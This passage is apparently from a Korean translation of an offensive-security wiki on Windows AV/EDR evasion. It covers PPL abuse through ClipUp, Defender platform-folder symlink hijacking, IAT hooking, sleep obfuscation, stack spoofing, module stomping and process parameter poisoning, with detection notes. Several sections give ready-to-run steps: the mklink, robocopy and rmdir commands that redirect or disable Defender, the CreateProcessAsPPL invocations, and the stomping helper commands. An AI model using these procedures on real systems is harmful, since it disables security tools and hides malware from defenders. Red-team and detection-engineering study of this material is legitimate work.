- **Sysmon 15:** `.sys:changelist` 생성은 BTR 스테이징에서 항상 발생합니다. 같은 `.sys`에 연결된 `.dat` ADS는 특히 의심스러운데, 정상적인 Defender는 일반적으로 피드백을 `C:\ProgramData\Microsoft\Windows Defender\Scans\RebootActions\` 아래에 저장하기 때문입니다.
- **System 7045 없이 Sysmon 12/13:** `Args=...:changelist` 및 `Group=Boot Bus Extender`를 포함하는 `HKLM\SYSTEM\CurrentControlSet\Services\<random>`의 직접 생성을, 이에 대응하는 SCM 설치 이벤트가 없는 경우와 상관 분석합니다.
- **Sysmon 6 -> 23:** Defender 계보가 아닌 경로에서 알려진 BTR 드라이버가 로드된 후 `System`/PID 4에 의해 파일 삭제가 발생하는지, 특히 보안 바이너리의 삭제 여부를 상관 분석합니다.
- **Sysmon 11 -> 23:** `System`/PID 4가 `\SystemRoot\Temp\BootClean.log`를 빠르게 생성한 후 삭제하는 경우 경고합니다.
- `SeLoadDriverPrivilege`의 할당 및 활성화를 제한하고 감사하세요. Microsoft 서명만으로는 충분한 신뢰 근거가 되지 않습니다. 보안 도구 드라이버를 `cmd.exe`, PowerShell 또는 알 수 없는 프로세스가 스테이징하는 경우에는 더욱 그렇습니다.

## <span class="translation-source-anchor" id="abusing-protected-process-light-ppl-to-tamper-avedr-with-lolbins"></span>LOLBIN으로 PPL(Protected Process Light)을 악용해 AV/EDR 변조하기

PPL(Protected Process Light)은 서명자/수준 계층 구조를 적용하여, 보호 수준이 같거나 더 높은 프로세스만 서로를 변조할 수 있도록 합니다. 공격 관점에서 PPL 사용 바이너리를 합법적으로 실행하고 인수를 제어할 수 있다면, 로깅과 같은 정상 기능을 제한된 PPL 기반 쓰기 프리미티브로 전환해 AV/EDR이 사용하는 보호 디렉터리에 쓸 수 있습니다.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

프로세스를 PPL로 실행하는 조건
- 대상 EXE(및 로드되는 모든 DLL)는 PPL을 지원하는 EKU로 서명되어야 합니다.
- 다음 플래그를 사용해 CreateProcess로 프로세스를 만들어야 합니다: `EXTENDED_STARTUPINFO_PRESENT | CREATE_PROTECTED_PROCESS`.
- 바이너리의 서명자와 일치하는 호환 가능한 보호 수준을 요청해야 합니다(예: 맬웨어 방지 서명자는 `PROTECTION_LEVEL_ANTIMALWARE_LIGHT`, Windows 서명자는 `PROTECTION_LEVEL_WINDOWS`). 잘못된 수준을 지정하면 생성에 실패합니다.

PP/PPL 및 LSASS 보호에 관한 더 폭넓은 소개도 여기에서 확인하세요:

{{#ref}}
stealing-credentials/credentials-protections.md
{{#endref}}

실행기 도구
- 오픈 소스 도우미: CreateProcessAsPPL(보호 수준을 선택하고 대상 EXE에 인수를 전달):
  - [https://github.com/2x7EQ13/CreateProcessAsPPL](https://github.com/2x7EQ13/CreateProcessAsPPL)<sup>[[19]](#references)</sup>
- 사용 패턴:

```text
CreateProcessAsPPL.exe <level 0..4> <path-to-ppl-capable-exe> [args...]
# example: spawn a Windows-signed component at PPL level 1 (Windows)
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe <args>
# example: spawn an anti-malware signed component at level 3
CreateProcessAsPPL.exe 3 <anti-malware-signed-exe> <args>
```

LOLBIN 프리미티브: ClipUp.exe
- 서명된 시스템 바이너리 `C:\Windows\System32\ClipUp.exe`는 자체적으로 새 프로세스를 시작하며, 호출자가 지정한 경로에 로그 파일을 쓰는 매개변수를 받습니다.
- PPL 프로세스로 실행하면 PPL 권한으로 파일 쓰기가 수행됩니다.
- ClipUp은 공백이 포함된 경로를 구문 분석할 수 없습니다. 일반적으로 보호되는 위치를 가리킬 때는 8.3 짧은 경로를 사용하세요.

8.3 짧은 경로 도우미
- 짧은 이름 나열: 각 상위 디렉터리에서 `dir /x`를 실행합니다.
- cmd에서 짧은 경로 파생: `for %A in ("C:\ProgramData\Microsoft\Windows Defender\Platform") do @echo %~sA`

악용 체인(개요)
1) 런처(예: CreateProcessAsPPL)를 사용해 `CREATE_PROTECTED_PROCESS`로 PPL 실행이 가능한 LOLBIN(ClipUp)을 시작합니다.
2) ClipUp 로그 경로 인수를 전달해 보호된 AV 디렉터리(예: Defender Platform)에 파일을 생성하도록 합니다. 필요한 경우 8.3 짧은 이름을 사용합니다.
3) 대상 바이너리가 실행 중 AV에 의해 일반적으로 열려 있거나 잠기는 경우(예: MsMpEng.exe), AV가 시작되기 전에 파일을 쓰도록 자동 시작 서비스를 설치해 부팅 시점으로 예약하고, 해당 서비스가 확실히 먼저 실행되게 합니다. Process Monitor(부팅 로깅)로 부팅 순서를 확인합니다.
4) 재부팅하면 AV가 바이너리를 잠그기 전에 PPL 권한으로 파일 쓰기가 수행되어 대상 파일이 손상되고 시작이 차단됩니다.

실행 예(안전을 위해 경로를 삭제하거나 축약함):

```text
# Run ClipUp as PPL at Windows signer level (1) and point its log to a protected folder using 8.3 names
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe -ppl C:\PROGRA~3\MICROS~1\WINDOW~1\Platform\<ver>\samplew.dll
```

참고 및 제약 사항
- ClipUp이 쓰는 내용은 위치 외에는 제어할 수 없습니다. 따라서 이 프리미티브는 정밀한 콘텐츠 삽입보다는 손상시키는 용도에 적합합니다.
- 서비스를 설치하고 시작할 수 있는 로컬 관리자/SYSTEM 권한과 재부팅 가능 시간이 필요합니다.
- 타이밍이 중요합니다. 대상 파일이 열려 있지 않아야 하며, 부팅 시 실행하면 파일 잠금을 피할 수 있습니다.

탐지
- 특히 비표준 런처가 부모 프로세스인 경우, 부팅 전후에 비정상적인 인수로 `ClipUp.exe`가 생성되는지 확인합니다.
- 의심스러운 바이너리를 자동 시작하도록 설정된 새 서비스와 Defender/AV보다 항상 먼저 시작되는 서비스를 확인합니다. Defender 시작 실패에 앞서 발생한 서비스 생성/수정 내역을 조사합니다.
- Defender 바이너리/Platform 디렉터리에 대한 파일 무결성 모니터링을 수행하고, 보호된 프로세스 플래그가 있는 프로세스의 예상치 못한 파일 생성/수정을 확인합니다.
- ETW/EDR 텔레메트리: `CREATE_PROTECTED_PROCESS`로 생성된 프로세스와 AV가 아닌 바이너리의 비정상적인 PPL 수준 사용을 확인합니다.

완화 방법
- WDAC/Code Integrity: PPL로 실행할 수 있는 서명된 바이너리와 해당 바이너리를 실행할 수 있는 부모 프로세스를 제한하고, 정당한 상황이 아닌 경우 ClipUp 호출을 차단합니다.
- 서비스 보안 관리: 자동 시작 서비스의 생성/수정을 제한하고 시작 순서 조작을 모니터링합니다.
- Defender 변조 방지 및 조기 실행 보호 기능이 활성화되어 있는지 확인하고, 바이너리 손상을 시사하는 시작 오류를 조사합니다.
- 환경과 호환되는 경우 보안 도구가 있는 볼륨에서 8.3 짧은 이름 생성을 비활성화하는 방안을 고려합니다(충분히 테스트하세요).

## <span class="translation-source-anchor" id="tampering-microsoft-defender-via-platform-version-folder-symlink-hijack"></span>플랫폼 버전 폴더 심볼릭 링크 하이재킹을 통한 Microsoft Defender 변조

Windows Defender는 다음 경로 아래의 하위 폴더를 열거하여 실행할 플랫폼을 선택합니다.
- `C:\ProgramData\Microsoft\Windows Defender\Platform\`

가장 높은 사전식 버전 문자열(예: `4.18.25070.5-0`)을 가진 하위 폴더를 선택한 다음, 해당 위치에서 Defender 서비스 프로세스를 시작합니다(서비스/레지스트리 경로도 이에 맞게 업데이트). 이 선택 과정은 디렉터리 재분석 지점(심볼릭 링크)을 포함한 디렉터리 항목을 신뢰합니다. 관리자는 이를 이용해 Defender를 공격자가 쓰기 가능한 경로로 리디렉션하여 DLL 사이드로딩을 수행하거나 서비스를 중단시킬 수 있습니다.<sup>[[21]](#references)[[22]](#references)</sup>

전제 조건
- 로컬 관리자(Platform 폴더에 디렉터리/심볼릭 링크를 만들어야 함)
- 재부팅하거나 Defender 플랫폼을 다시 선택하도록 트리거할 수 있는 권한(부팅 시 서비스 재시작)
- 기본 제공 도구만 필요함(mklink)

작동하는 이유
- Defender는 자체 폴더에 대한 쓰기를 차단하지만, 플랫폼 선택 시 디렉터리 항목을 신뢰하고 대상이 보호된/신뢰할 수 있는 경로로 연결되는지 확인하지 않은 채 사전식으로 가장 높은 버전을 선택합니다.

단계별 예시
1) 현재 플랫폼 폴더의 쓰기 가능한 복사본을 준비합니다. 예: `C:\TMP\AV`:
```cmd
set SRC="C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.25070.5-0"
set DST="C:\TMP\AV"
robocopy %SRC% %DST% /MIR
```
2) Platform 폴더 안에 사용자의 폴더를 가리키는 더 높은 버전 번호의 디렉터리 심볼릭 링크를 만듭니다:
```cmd
mklink /D "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0" "C:\TMP\AV"
```
3) 플랫폼 선택을 트리거합니다(재부팅 권장):
```cmd
shutdown /r /t 0
```
4) MsMpEng.exe(WinDefend)가 리디렉션된 경로에서 실행되는지 확인합니다:
```powershell
Get-Process MsMpEng | Select-Object Id,Path
# or
wmic process where name='MsMpEng.exe' get ProcessId,ExecutablePath
```
새 프로세스 경로가 `C:\TMP\AV\` 아래에 표시되고 서비스 구성/레지스트리에도 해당 위치가 반영되어야 합니다.

익스플로잇 이후 선택지
- DLL 사이드로딩/코드 실행: Defender 프로세스에서 코드를 실행하도록 Defender가 애플리케이션 디렉터리에서 로드하는 DLL을 배치하거나 교체합니다. 위의 [DLL 사이드로딩 및 프록시](#dll-sideloading--proxying) 섹션을 참조하세요.
- 서비스 종료/거부: 버전 심볼릭 링크를 제거하면 다음 시작 시 구성된 경로가 확인되지 않아 Defender가 시작되지 않습니다:
```cmd
rmdir "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0"
```

> [!TIP]
> 이 기법만으로는 권한 상승이 이루어지지 않으며, 관리자 권한이 필요합니다.

## <span class="translation-source-anchor" id="apiiat-hooking--call-stack-spoofing-with-pic-crystal-kit-style"></span>PIC를 이용한 API/IAT 후킹 및 호출 스택 스푸핑(Crystal Kit 방식)

레드팀은 모듈의 Import Address Table(IAT)을 후킹하고 선택한 API를 공격자가 제어하는 위치 독립 코드(PIC)로 라우팅하여 런타임 회피 기능을 C2 임플란트에서 대상 모듈 자체로 옮길 수 있습니다. 이 방식은 여러 키트가 노출하는 제한적인 API 범위(예: CreateProcessA)를 넘어 회피 기능을 일반화하고, 동일한 보호 기능을 BOF와 사후 침투 DLL에도 확장합니다.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

상위 수준 접근 방식
- 리플렉티브 로더(앞에 추가하거나 동반 모듈로 로드)를 사용해 대상 모듈과 함께 PIC 블롭을 스테이징합니다. PIC는 자체 완결적이어야 하며 위치 독립적이어야 합니다.
- 호스트 DLL이 로드될 때 IMAGE_IMPORT_DESCRIPTOR를 순회하며 대상 가져오기 항목(예: CreateProcessA/W, CreateThread, LoadLibraryA/W, VirtualAlloc)의 IAT 엔트리를 패치해 경량 PIC 래퍼를 가리키게 합니다.
- 각 PIC 래퍼는 실제 API 주소로 테일 콜하기 전에 회피 동작을 실행합니다. 일반적인 회피 동작은 다음과 같습니다:
  - 호출 전후로 메모리를 마스킹/마스킹 해제합니다(예: 비콘 영역 암호화, RWX→RX 전환, 페이지 이름/권한 변경). 호출 후에는 원래 상태로 복원합니다.
  - 호출 스택 스푸핑: 정상적인 스택을 구성하고 대상 API로 진입해 호출 스택 분석 결과가 예상된 프레임으로 확인되게 합니다.<sup>[[9]](#references)</sup>
- 호환성을 위해 Aggressor 스크립트(또는 이에 준하는 도구)가 Beacon, BOF 및 사후 침투 DLL에서 후킹할 API를 등록할 수 있도록 인터페이스를 내보냅니다.

여기서 IAT 후킹을 사용하는 이유
- 도구 코드를 수정하거나 Beacon이 특정 API를 프록시하도록 의존하지 않고도 후킹된 가져오기 항목을 사용하는 모든 코드에 적용됩니다.
- 사후 침투 DLL도 적용 대상입니다. LoadLibrary*를 후킹하면 모듈 로드(예: System.Management.Automation.dll, clr.dll)를 가로채고 해당 모듈의 API 호출에도 동일한 메모리 마스킹/스택 회피를 적용할 수 있습니다.
- CreateProcessA/W를 래핑하면 호출 스택 기반 탐지를 우회하면서 프로세스를 생성하는 사후 침투 명령을 안정적으로 사용할 수 있습니다.

간단한 IAT 후킹 개요(x64 C/C++ 의사 코드)
```c
// For each IMAGE_IMPORT_DESCRIPTOR
//  For each thunk in the IAT
//    if imported function == "CreateProcessA"
//       WriteProcessMemory(local): IAT[idx] = (ULONG_PTR)Pic_CreateProcessA_Wrapper;
// Wrapper performs: mask(); stack_spoof_call(real_CreateProcessA, args...); unmask();
```
참고
- 재배치/ASLR이 적용된 뒤, 가져오기 항목을 처음 사용하기 전에 패치를 적용합니다. TitanLdr/AceLdr 같은 리플렉티브 로더는 로드된 모듈의 DllMain에서 후킹하는 방식을 보여줍니다.
- 래퍼는 작고 PIC에 안전하게 유지합니다. 패치 전에 캡처한 원래 IAT 값이나 LdrGetProcedureAddress를 통해 실제 API를 확인합니다.
- PIC에는 RW → RX 전환을 사용하고, 쓰기 및 실행이 가능한 페이지를 남겨 두지 않습니다.

호출 스택 스푸핑 스텁
- Draugr 방식의 PIC 스텁은 정상 모듈 내부의 반환 주소로 구성된 가짜 호출 체인을 만든 뒤 실제 API로 전환합니다.
- 이를 통해 Beacon/BOF에서 민감한 API로 이어지는 표준 호출 스택을 기대하는 탐지를 무력화합니다.
- 스택 절단/스택 스티칭 기법과 결합해 API 프롤로그에 도달하기 전에 예상 프레임 안에 진입합니다.

운영 통합
- 리플렉티브 로더를 post‑ex DLL 앞에 추가하면 DLL이 로드될 때 PIC와 후크가 자동으로 초기화됩니다.
- Aggressor 스크립트를 사용해 대상 API를 등록하면 Beacon과 BOF가 코드 변경 없이 동일한 회피 경로의 이점을 투명하게 누릴 수 있습니다.

탐지/DFIR 고려 사항
- IAT 무결성: 이미지에 속하지 않는(힙/익명) 주소로 해석되는 항목, 가져오기 포인터의 주기적 검증.
- 스택 이상: 로드된 이미지에 속하지 않는 반환 주소, 이미지 외부 PIC로의 급격한 전환, 일관되지 않은 RtlUserThreadStart 계보.
- 로더 원격 측정: 프로세스 내부의 IAT 쓰기, 가져오기 썽크를 수정하는 초기 DllMain 활동, 로드 시 예기치 않게 생성되는 RX 영역.
- 이미지 로드 회피: LoadLibrary*를 후킹하는 경우, 메모리 마스킹 이벤트와 연관된 자동화/CLR 어셈블리의 의심스러운 로드를 모니터링합니다.

관련 구성 요소 및 예시
- 로드 중 IAT 패치를 수행하는 리플렉티브 로더(예: TitanLdr, AceLdr)
- 메모리 마스킹 후크(예: simplehook) 및 스택 절단 PIC(stackcutting)
- PIC 호출 스택 스푸핑 스텁(예: Draugr)


## <span class="translation-source-anchor" id="import-time-iat-hooking--sleep-obfuscation-crystal-palacepico"></span>가져오기 시점 IAT 후킹 + 슬립 난독화(Crystal Palace/PICO)

### <span class="translation-source-anchor" id="import-time-iat-hooks-via-a-resident-pico"></span>상주 PICO를 통한 가져오기 시점 IAT 후크

리플렉티브 로더를 제어할 수 있다면 로더의 `GetProcAddress` 포인터를 후크를 먼저 확인하는 사용자 지정 리졸버로 교체해 `ProcessImports()` 중에 **가져오기를 후킹**할 수 있습니다:<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

- 임시 로더 PIC가 자체 메모리를 해제한 뒤에도 살아남는 **상주 PICO** (지속형 PIC 객체)를 빌드합니다.
- 로더의 가져오기 리졸버를 덮어쓰는 `setup_hooks()` 함수를 내보냅니다(예: `funcs.GetProcAddress = _GetProcAddress`).
- `_GetProcAddress`에서 서수 가져오기는 건너뛰고 `__resolve_hook(ror13hash(name))`와 같은 해시 기반 후크 조회를 사용합니다. 후크가 있으면 반환하고, 그렇지 않으면 실제 `GetProcAddress`에 위임합니다.
- Crystal Palace의 `addhook "MODULE$Func" "hook"` 항목으로 링크 시점에 후크 대상을 등록합니다. 후크는 상주 PICO 내부에 있으므로 계속 유효합니다.

이 방식은 로드 후 로드된 DLL의 코드 섹션을 패치하지 않고도 **가져오기 시점의 IAT 리디렉션**을 구현합니다.

### <span class="translation-source-anchor" id="forcing-hookable-imports-when-the-target-uses-peb-walking"></span>대상이 PEB 워킹을 사용할 때 후킹 가능한 가져오기 강제하기

가져오기 시점 후크는 해당 함수가 실제로 대상의 IAT에 있을 때만 작동합니다. 모듈이 PEB 워크와 해시를 통해 API를 확인하는 경우(가져오기 항목 없음), 로더의 `ProcessImports()` 경로가 이를 처리하도록 실제 가져오기를 강제합니다:

- 해시 기반 내보내기 확인(예: `GetSymbolAddress(..., HASH_FUNC_WAIT_FOR_SINGLE_OBJECT)`)을 `&WaitForSingleObject`와 같은 직접 참조로 바꿉니다.
- 컴파일러는 IAT 항목을 생성하므로, 리플렉티브 로더가 가져오기를 확인할 때 가로챌 수 있습니다.

### <span class="translation-source-anchor" id="ekko-style-sleepidle-obfuscation-without-patching-sleep"></span>`Sleep()`을 패치하지 않는 Ekko 스타일의 절전/유휴 난독화

`Sleep`을 패치하는 대신, 임플란트가 사용하는 **실제 대기/IPC 프리미티브** (`WaitForSingleObject(Ex)`, `WaitForMultipleObjects`, `ConnectNamedPipe`)를 후킹합니다. 긴 대기의 경우, 유휴 상태에서 메모리 내 이미지를 암호화하는 Ekko 스타일 난독화 체인으로 호출을 감쌉니다.<sup>[[31]](#references)[[27]](#references)</sup>

- `CreateTimerQueueTimer`를 사용해 `CONTEXT` 프레임을 조작하여 `NtContinue`를 호출하는 콜백 시퀀스를 예약합니다.
- 일반적인 체인(x64): 이미지 권한을 `PAGE_READWRITE`로 설정 → 전체 매핑 이미지에 `advapi32!SystemFunction032`를 사용해 RC4 암호화 → 차단 대기 수행 → RC4 복호화 → PE 섹션을 순회하며 **섹션별 권한 복원** → 완료 신호 전송.
- `RtlCaptureContext`는 템플릿 `CONTEXT`를 제공합니다. 이를 여러 프레임으로 복제하고 각 단계를 호출하도록 레지스터(`Rip/Rcx/Rdx/R8/R9`)를 설정합니다.

운영상 세부 사항: 긴 대기에는 “성공”(예: `WAIT_OBJECT_0`)을 반환해 이미지가 가려진 동안 호출자가 계속 진행하도록 합니다. 이 패턴은 유휴 시간대에 스캐너로부터 모듈을 숨기고, 기존의 “패치된 `Sleep()`” 시그니처를 피합니다.

탐지 아이디어(텔레메트리 기반)
- `CreateTimerQueueTimer` 콜백이 `NtContinue`를 가리키는 버스트.
- 큰 연속 이미지 크기 버퍼에 `advapi32!SystemFunction032`를 사용.
- 넓은 범위에 `VirtualProtect`를 적용한 뒤 사용자 지정 방식으로 섹션별 권한 복원.

### <span class="translation-source-anchor" id="runtime-cfg-registration-for-sleep-obfuscation-gadgets"></span>절전 난독화 가젯을 위한 런타임 CFG 등록

CFG가 활성화된 대상에서는 `jmp [rbx]` 또는 `jmp rdi` 같은 함수 중간 가젯으로 처음 간접 점프할 때, 해당 가젯이 모듈의 CFG 메타데이터에 없으므로 프로세스가 대개 `STATUS_STACK_BUFFER_OVERRUN` 오류로 충돌합니다. 강화된 프로세스에서 Ekko/Kraken 스타일 체인을 계속 작동시키려면:<sup>[[30]](#references)</sup>

- 체인이 사용하는 모든 간접 대상 주소를 `NtSetInformationVirtualMemory(..., VmCfgCallTargetInformation, ...)` 및 `CFG_CALL_TARGET_VALID` 항목으로 등록합니다.
- 로드된 이미지(`ntdll`, `kernel32`, `advapi32`) 내부 주소의 경우, `MEMORY_RANGE_ENTRY`는 **이미지 베이스**에서 시작해 **전체 이미지 크기**를 포함해야 합니다.
- 수동 매핑/PIC/스톰프된 영역의 경우에는 대신 **할당 베이스**와 할당 크기를 사용합니다.
- 디스패치 가젯뿐 아니라 간접적으로 도달하는 익스포트(`NtContinue`, `SystemFunction032`, `VirtualProtect`, `GetThreadContext`, `SetThreadContext`, 대기/이벤트 시스템 호출)와 간접 대상이 될 공격자 제어 실행 섹션도 모두 표시합니다.

이렇게 하면 ROP/JOP 스타일 절전 체인을 “CFG가 없는 프로세스에서만 작동”하는 방식에서 `explorer.exe`, 브라우저, `svchost.exe` 및 `/guard:cf`로 컴파일된 기타 엔드포인트에서도 재사용할 수 있는 프리미티브로 바꿀 수 있습니다.

### <span class="translation-source-anchor" id="cet-safe-stack-spoofing-for-sleeping-threads"></span>절전 중인 스레드를 위한 CET 안전 스택 스푸핑

전체 `CONTEXT`를 교체하는 방식은 흔적이 크고 CET 섀도 스택 시스템에서 문제가 발생할 수 있습니다. 스푸핑된 `Rip`가 하드웨어 섀도 스택과 일치해야 하기 때문입니다. 더 안전한 절전 마스킹 패턴은 다음과 같습니다.<sup>[[30]](#references)</sup>

- 같은 프로세스의 다른 스레드를 선택하고 `NtQueryInformationThread`를 통해 해당 스레드의 `NT_TIB`/TEB 스택 경계(`StackBase`, `StackLimit`)를 읽습니다.
- 현재 스레드의 실제 TEB/TIB를 백업합니다.
- 실제 절전 컨텍스트를 `GetThreadContext`로 캡처합니다.
- 스푸핑 컨텍스트에는 실제 `Rip`만 **복사하고** , 스푸핑된 `Rsp`/스택 상태는 그대로 둡니다.
- 절전 구간 동안 스푸핑된 스레드의 `NT_TIB`를 현재 TEB에 복사해 스택 워커가 합법적인 스택 범위 안에서 언와인드하도록 합니다.
- 대기가 끝나면 원래 TIB와 스레드 컨텍스트를 복원합니다.

이렇게 하면 CET와 일관된 명령 포인터를 유지하는 동시에, TEB 스택 메타데이터를 신뢰해 언와인드를 검증하는 EDR 스택 워커를 속일 수 있습니다.

### <span class="translation-source-anchor" id="apc-based-alternative-kraken-mask"></span>APC 기반 대안: Kraken Mask

타이머 큐 디스패치의 시그니처가 너무 뚜렷하다면, 동일한 절전-암호화-스푸핑-복원 절차를 큐에 넣은 APC를 사용해 일시 중단된 헬퍼 스레드에서 실행할 수 있습니다.<sup>[[27]](#references)</sup>

- `NtTestAlert`를 진입점으로 하는 헬퍼 스레드를 생성합니다.
- 준비된 `CONTEXT` 프레임/APC를 `NtQueueApcThread`로 큐에 넣고 `NtAlertResumeThread`로 처리합니다.
- 기본 64KB 스레드 스택이 고갈되지 않도록 체인 상태를 헬퍼 스택 대신 힙에 저장합니다.
- `NtSignalAndWaitForSingleObject`를 사용해 시작 이벤트에 원자적으로 신호를 보내고 대기 상태로 들어갑니다.
- 스택이 반쯤 복원된 상태를 스캐너가 포착할 수 있는 경쟁 구간을 줄이려면 TIB/컨텍스트를 복원하기 전에 메인 스레드를 일시 중단합니다(`NtSuspendThread` → 복원 → `NtResumeThread`).

이 방식은 동일한 RC4 마스킹 및 스택 스푸핑 목표를 유지하면서 `CreateTimerQueueTimer` + `NtContinue` 시그니처를 헬퍼 스레드/APC 시그니처로 대체합니다.

추가 탐지 아이디어
- 절전, 대기 또는 APC 디스패치 직전에 호출되는 `NtSetInformationVirtualMemory`와 `VmCfgCallTargetInformation`.
- `WaitForSingleObject(Ex)`, `NtWaitForSingleObject`, `NtSignalAndWaitForSingleObject` 또는 `ConnectNamedPipe` 전후로 감싸서 호출되는 `GetThreadContext`/`SetThreadContext`.
- `NtQueryInformationThread` 호출 후 현재 스레드의 TEB/TIB 스택 경계에 직접 쓰기.
- `SystemFunction032`, `VirtualProtect` 또는 섹션 권한 복원 헬퍼에 간접적으로 도달하는 `NtQueueApcThread`/`NtAlertResumeThread` 체인.
- 서명된 모듈 내부에서 `FF 23`(`jmp [rbx]`) 또는 `FF E7`(`jmp rdi`) 같은 짧은 가젯 시그니처를 디스패치 피벗으로 반복 사용.


## <span class="translation-source-anchor" id="precision-module-stomping"></span>정밀 모듈 스톰핑

모듈 스톰핑은 눈에 띄는 비공개 실행 메모리를 할당하거나 새 희생 DLL을 로드하는 대신, **대상 프로세스에 이미 매핑된 DLL의 `.text` 섹션에서 페이로드를 실행합니다** . 덮어쓰기 대상은 프로세스가 여전히 필요로 하는 코드 경로를 손상시키지 않고 코드 영역에 페이로드를 수용할 수 있는 **로드된 디스크 기반 이미지**여야 합니다.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="reliable-target-selection"></span>신뢰할 수 있는 대상 선택

`uxtheme.dll` 또는 `comctl32.dll` 같은 일반 모듈을 대상으로 한 무분별한 스톰핑은 취약합니다. DLL이 원격 프로세스에 로드되어 있지 않을 수 있고, 코드 영역이 너무 작으면 프로세스가 충돌할 수 있습니다. 더 신뢰할 수 있는 절차는 다음과 같습니다.

1. 대상 프로세스의 모듈을 열거하고, 이미 로드된 DLL의 **이름만 포함하는 목록**을 유지합니다.
2. 먼저 페이로드를 빌드하고 **정확한 바이트 크기**를 기록합니다.
3. 디스크에서 후보 DLL을 검색하고 PE 섹션 **`.text` `Misc_VirtualSize`** 를 페이로드 크기와 비교합니다. 이 값은 **메모리에 매핑될 때** 실행 섹션의 크기를 반영하므로 파일 크기보다 중요합니다.
4. **내보내기 주소 테이블(EAT)** 을 분석하고 내보낸 함수의 RVA를 스톰프 시작 오프셋으로 선택합니다.
5. **영향 범위**를 계산합니다. 페이로드가 선택한 함수의 경계를 넘으면 메모리에 그 뒤로 배치된 인접 내보내기 항목을 덮어씁니다.

실제 사례에서 흔히 볼 수 있는 정찰/선택 도우미:

```cmd
list-process-dlls.exe -p <PID> -n -o c:\payloads\modules.txt
python find-stompable-dlls.py -d c:\Windows\System32 -i c:\payloads\modules.txt <payload_size>
python dump-exports.py -f <dll_path>
python blast-radius.py -f <dll_path> -fnc <export_name> -s <payload_size>
```

운용 참고 사항
- `LoadLibrary`/예기치 않은 이미지 로드 관련 텔레메트리를 피하려면 원격 프로세스에 **이미 로드된** DLL을 우선적으로 사용합니다.
- 대상 애플리케이션의 일반적인 코드 경로가 스레드 생성 전후에 스톰프된 바이트를 실행할 수 있으므로, 거의 실행되지 않는 내보내기 항목을 우선적으로 선택합니다.
- 대형 임플란트는 전체 버퍼가 인젝터 소스에서 올바르게 표현되도록 셸코드 삽입 방식을 문자열 리터럴에서 **바이트 배열/중괄호 초기화자**로 바꿔야 하는 경우가 많습니다.

탐지 아이디어
- 더 흔한 비공개 RWX/RX 할당 대신 **이미지 기반 실행 페이지** (`MEM_IMAGE`, `PAGE_EXECUTE*`)에 원격 쓰기를 수행합니다.
- 메모리에 있는 바이트가 디스크의 백업 파일과 더 이상 일치하지 않는 내보내기 진입점.
- 최근 첫 바이트가 수정된 정상 DLL 내보내기 함수 안에서 실행을 시작하는 원격 스레드 또는 컨텍스트 전환.
- DLL `.text` 페이지를 대상으로 하는 의심스러운 `VirtualProtect(Ex)` / `WriteProcessMemory` 호출 시퀀스 뒤에 스레드 생성이 이어지는 경우.

## <span class="translation-source-anchor" id="process-parameter-poisoning-p3"></span>프로세스 매개 변수 오염(P3)

프로세스 매개 변수 오염(P3)은 기존의 원격 쓰기 경로(`VirtualAllocEx` + `WriteProcessMemory`)를 피하는 **프로세스 인젝션/EDR 우회** 기법입니다. 이미 실행 중인 대상에 바이트를 복사하는 대신, Windows가 **선택된 `CreateProcessW` 시작 매개 변수를 자식 프로세스에 복사**하고 이를 `PEB->ProcessParameters` (`RTL_USER_PROCESS_PARAMETERS`).<sup>[[28]](#references)[[29]](#references)</sup>

### <span class="translation-source-anchor" id="poisonable-carriers-copied-by-createprocessw"></span>`CreateProcessW`가 복사하는 오염 가능한 전달 매개체

유용한 전달 매개체:

- `lpCommandLine` → `RTL_USER_PROCESS_PARAMETERS.CommandLine`
- `lpEnvironment`(`CREATE_UNICODE_ENVIRONMENT` 사용) → `RTL_USER_PROCESS_PARAMETERS.Environment`
- `STARTUPINFO.lpReserved` → `RTL_USER_PROCESS_PARAMETERS.ShellInfo`

실제 전달 매개체의 제약 사항:

- `CreateProcessW`에서 `lpCommandLine`은 **쓰기 가능한 메모리**를 가리켜야 하며, 널 종결자를 포함해 **유니코드 문자 32,767개**로 제한됩니다.
- `lpEnvironment`는 연속된 `NAME=VALUE\0` 문자열로 구성되고 마지막에 여분의 `\0`이 붙는 유니코드 환경 블록이어야 합니다.
- `lpReserved`는 공식적으로 예약되어 있으므로, `ShellInfo` 매핑은 안정적으로 문서화된 계약이 아니라 구현 세부 사항으로 취급해야 합니다.

이를 통해 일반적인 프로세스 생성이 **페이로드 전송 원시 기능**으로 바뀝니다. 작업자는 공격자가 제어하는 시작 데이터를 사용해 자식 프로세스를 생성하고, Windows가 프로세스 간 복사를 수행하게 합니다.

### <span class="translation-source-anchor" id="remote-lookup-flow-without-remote-write-apis"></span>원격 쓰기 API를 사용하지 않는 원격 조회 흐름

자식 프로세스가 생성된 뒤에는 **읽기 전용** 원시 기능을 사용해 복사된 버퍼를 찾습니다:

1. `NtQueryInformationProcess(ProcessBasicInformation)` → `PROCESS_BASIC_INFORMATION.PebBaseAddress` 가져오기
2. 원격 `PEB` 읽기
3. `PEB.ProcessParameters` 따라가기
4. `RTL_USER_PROCESS_PARAMETERS` 읽기
5. 선택한 포인터 사용:
   - `parameters.CommandLine.Buffer`
   - `parameters.Environment`
   - `parameters.ShellInfo.Buffer`

최소 흐름:

```c
NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &retLen);
NtReadVirtualMemoryEx(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), &bytesRead, 0);
NtReadVirtualMemoryEx(hProcess, peb.ProcessParameters, &params, sizeof(params), &bytesRead, 0);
// params.CommandLine.Buffer / params.Environment / params.ShellInfo.Buffer
```

### <span class="translation-source-anchor" id="executing-the-copied-parameter-buffer"></span>복사된 매개변수 버퍼 실행하기

복사된 매개변수 영역은 일반적으로 실행 가능하지 않고 `RW`입니다. 일반적인 P3 체인은 다음과 같습니다:

1. 프로세스를 일반적으로 생성합니다(일시 중단하지 않음).
2. `NtProtectVirtualMemory` / `VirtualProtectEx`를 사용해 선택한 매개변수 페이지를 실행 가능하게 만듭니다.
